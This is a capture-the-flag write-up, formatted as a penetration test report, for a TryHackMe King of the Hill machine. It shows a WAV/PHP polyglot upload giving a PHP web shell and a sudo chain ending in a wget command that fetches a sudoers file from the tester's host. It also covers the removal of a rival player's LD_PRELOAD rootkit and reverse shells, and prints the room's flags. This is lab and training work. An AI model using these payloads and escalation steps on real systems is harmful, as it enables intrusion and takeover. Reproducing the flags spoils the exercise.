# Penetration Test Report

## Engagement: TryHackMe King of the Hill — Fireworks

**Room:** https://tryhackme.com/games/koth/145637
**Tester:** Splo1t (https://tryhackme.com/p/Splo1t)
**Target IPs:** 10.10.65.26, 10.10.201.213 (reassigned after a machine reset)
**Result:** Root achieved, prior title holder evicted, king status claimed and locked

---

## 1. Executive Summary

This engagement targeted a Linux King of the Hill machine named Fireworks. The objective was to gain root access, capture all available flags, and hold the king title by writing the player name into `/root/king.txt` while preventing other players from reclaiming it.

Initial access was obtained through an unauthenticated file upload vulnerability in a PHP web application, leading to remote code execution as `www-data`. A misconfigured sudo entry chain was then used to escalate to full root privileges. At the time root access was confirmed, another player already held the king title and had deployed a multi layered defense to protect it, including a rootkit, a self healing script, and standing reverse shell backdoors. Each defense was identified and neutralized, after which the title was claimed and hardened against further tampering.

Five flags were recovered during the engagement.

---

## 2. Scope and Methodology

Testing followed a standard external methodology:

1. Network and service reconnaissance
2. Anonymous service enumeration (FTP)
3. Web application enumeration and source review
4. Exploitation for initial foothold
5. Privilege escalation to root
6. Post exploitation flag collection
7. Adversary analysis and eviction of the existing title holder
8. Hardening of the captured objective

---

## 3. Reconnaissance

A full TCP port scan of the target identified the following open services:

| Port | Service | Notes |
|------|---------|-------|
| 21 | vsftpd 3.0.5 | Anonymous login permitted |
| 22 | OpenSSH 8.2p1 | |
| 80 | Apache 2.4.41 | Hosts a PHP application titled "Music Gallery Site" |
| 8443 | Apache | Reverse proxy to an unrelated Magento instance, not used in the final chain |

---

## 4. Anonymous FTP Enumeration

Anonymous FTP access exposed three files:

* `employees.txt`, a list of names later used for username guessing, ultimately not part of the working chain
* `id_rsa`, a passphrase protected SSH private key
* `memo.txt`, an internal note referencing the key, containing the first flag

**Flag 1 recovered from `memo.txt`:**
```
THM{30de7a3a91a5013b9f02017d91463dcf}
```

The private key passphrase was recovered offline using `ssh2john` and the `rockyou.txt` wordlist, yielding `trustno1`. The key did not authenticate against root or common usernames at this stage. It was later confirmed to belong to another player's account and was not part of the tester's entry path.

---

## 5. Web Application Enumeration

Directory brute forcing against port 80 revealed an exposed `/database/` directory containing a full SQL dump, `mgs_db.sql`. The dump contained MD5 hashed application credentials:

| Username | Hash | Cracked Value |
|----------|------|----------------|
| admin | 0192023a7bbd73250516f069df18b500 | admin123 |
| jsmith | 1254737c076cf867dc53d60a0364f38e | jsmith123 |

The application was identified as SourceCodester "Music Gallery Site v1.0," a publicly known vulnerable CMS associated with CVE 2023 0962 and CVE 2023 0963. The original vendor source code was retrieved and reviewed directly to confirm exact application logic rather than relying on assumptions from the published advisories, since the deployed instance had been modified.

---

## 6. Initial Access — Unauthenticated Remote Code Execution

Source review of `classes/Master.php`, function `save_music()`, showed that uploaded audio files were validated using `mime_content_type()` against the actual file content, but the stored file extension was taken directly from the client supplied filename with no whitelist enforcement.

A polyglot file was constructed consisting of a valid WAV header, satisfying the MIME check, followed by an embedded PHP payload:

```php
<?php system($_GET['cmd']); ?>
```

This file was uploaded with the filename `shell.php` to the `audio_file` field of:

```
POST /classes/Master.php?f=save_music
```

The server stored the file unmodified at `/uploads/audio/shell.php`. Requesting this path directly with a `cmd` parameter executed arbitrary commands as the web server user, confirmed via:

```
id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

---

## 7. Privilege Escalation

Enumeration of sudo rights from the `www-data` context returned:

```
User www-data may run the following commands:
    (steven) NOPASSWD: ALL
```

Switching context to `steven` and re checking sudo rights returned:

```
User steven may run the following commands:
    (ALL) NOPASSWD: /usr/bin/wget
```

`wget` executed with root privileges is a documented arbitrary file write primitive. It was used to write a sudoers drop in file granting the web server user unrestricted root command execution:

```
sudo -u steven sudo wget -O /etc/sudoers.d/pwn http://<tester>:8888/sudoers_pwn
```

Content of the planted file:
```
www-data ALL=(ALL) NOPASSWD: ALL
```

This provided direct, persistent root command execution without repeating the two hop chain on each use.

---

## 8. Post Exploitation Flag Collection

With root access confirmed, the following flags were located and recovered.

**Flag 2, `/root/root.txt`:**
```
THM{c10cb482df0850eae5e48ba192165d83}
```

**Flag 3, `/home/david/david.txt`:**
```
THM{d0391c63e4e9809d54a2c3d78f71715a}
```

**Flag 4, `/home/steven/steven.txt`:**
```
THM{643f352c0246f7918f1bb6e8eb65e893}
```

**Flag 5, `/home/thomas/thomas.txt`:**
```
THM{b65908f7740a6e56aa97fbdeed46a9d2}
```

---

## 9. Adversary Analysis — Existing King Defenses

Upon reaching root, `/root/king.txt` was found to already contain another player's name, and repeated attempts to overwrite it were silently reverted. Investigation identified a layered defense that had been planted by the prior title holder.

| Component | Description |
|-----------|-------------|
| Immutable file attributes | `chattr +ia` applied to `/root/king.txt` and `/root` itself, blocking writes and deletion through normal tools even with root privileges |
| LD_PRELOAD rootkit | A malicious shared object disguised as `/lib/libpcre.so.3`, registered in `/etc/ld.so.preload`, injected into every dynamically linked process on the host. It concealed its own file content from standard tools and interfered with attempts to clear the immutable attribute |
| Self healing persistence script | `/home/david/hold.sh`, a continuous loop that cleared the immutable attribute, rewrote the file with the attacker's name, and reapplied the attribute once per second |
| Sudo misconfiguration abuse | The account `david` held passwordless sudo on `/usr/bin/nmap`, a documented privilege escalation vector, allowing a restricted shell to issue root level commands |
| Standing reverse shell backdoors | Multiple python based interactive shell payloads maintaining outbound connections to an external address on ports 5558 and 5559, running as root and independent of the original web vulnerability |
| Active countermeasures | During remediation, the binaries `busybox` and `chattr` were stripped of execute permission in real time as they were used, indicating live monitoring and response from the opposing player |
| Shared credential distribution | The SSH private key recovered from anonymous FTP was pre installed in the `authorized_keys` file of three separate accounts, enabling repeated re entry without repeating the original exploitation chain |

---

## 10. Remediation and Eviction Actions

The following actions were taken in sequence to neutralize the above defenses and secure the objective:

1. Used the statically linked `busybox` binary, which does not consult `/etc/ld.so.preload`, to confirm and remove the rootkit reference and delete the malicious shared object.
2. Terminated the persistence script and reverse shell processes using Python's `os.kill()` directly, after standard shell kill commands proved unreliable.
3. Revoked the shared SSH key by clearing `authorized_keys` for all three affected accounts and locked the primary offending account's password.
4. Rebooted the host to clear any remaining memory resident components not directly observed.
5. When the `chattr` binary was stripped of execute permission in response, the immutable attribute was cleared using a raw `ioctl()` system call issued from Python (`FS_IOC_SETFLAGS` with `FS_IMMUTABLE_FL` and `FS_APPEND_FL`), bypassing dependency on the `chattr` binary entirely.
6. Wrote the tester's name into `/root/king.txt` and reapplied the immutable and append only attributes using the same low level method.
7. Added firewall rules via `iptables` to drop inbound and outbound traffic to the identified opposing source addresses.
8. Established a recurring automated check to detect and immediately remediate any further tampering attempt for the remainder of the engagement window.

---

## 11. Final State

```
/root/king.txt : Splo1t
Attributes     : immutable, append only
```

All known persistence mechanisms belonging to the previous title holder were removed. Credentials and network access used for reentry were revoked. The objective was confirmed stable for the remainder of the monitored session.

---

## 12. Flags Summary

| Order | Flag | Location |
|-------|------|----------|
| 1 | THM{30de7a3a91a5013b9f02017d91463dcf} | FTP memo.txt |
| 2 | THM{c10cb482df0850eae5e48ba192165d83} | /root/root.txt |
| 3 | THM{d0391c63e4e9809d54a2c3d78f71715a} | /home/david/david.txt |
| 4 | THM{643f352c0246f7918f1bb6e8eb65e893} | /home/steven/steven.txt |
| 5 | THM{b65908f7740a6e56aa97fbdeed46a9d2} | /home/thomas/thomas.txt |
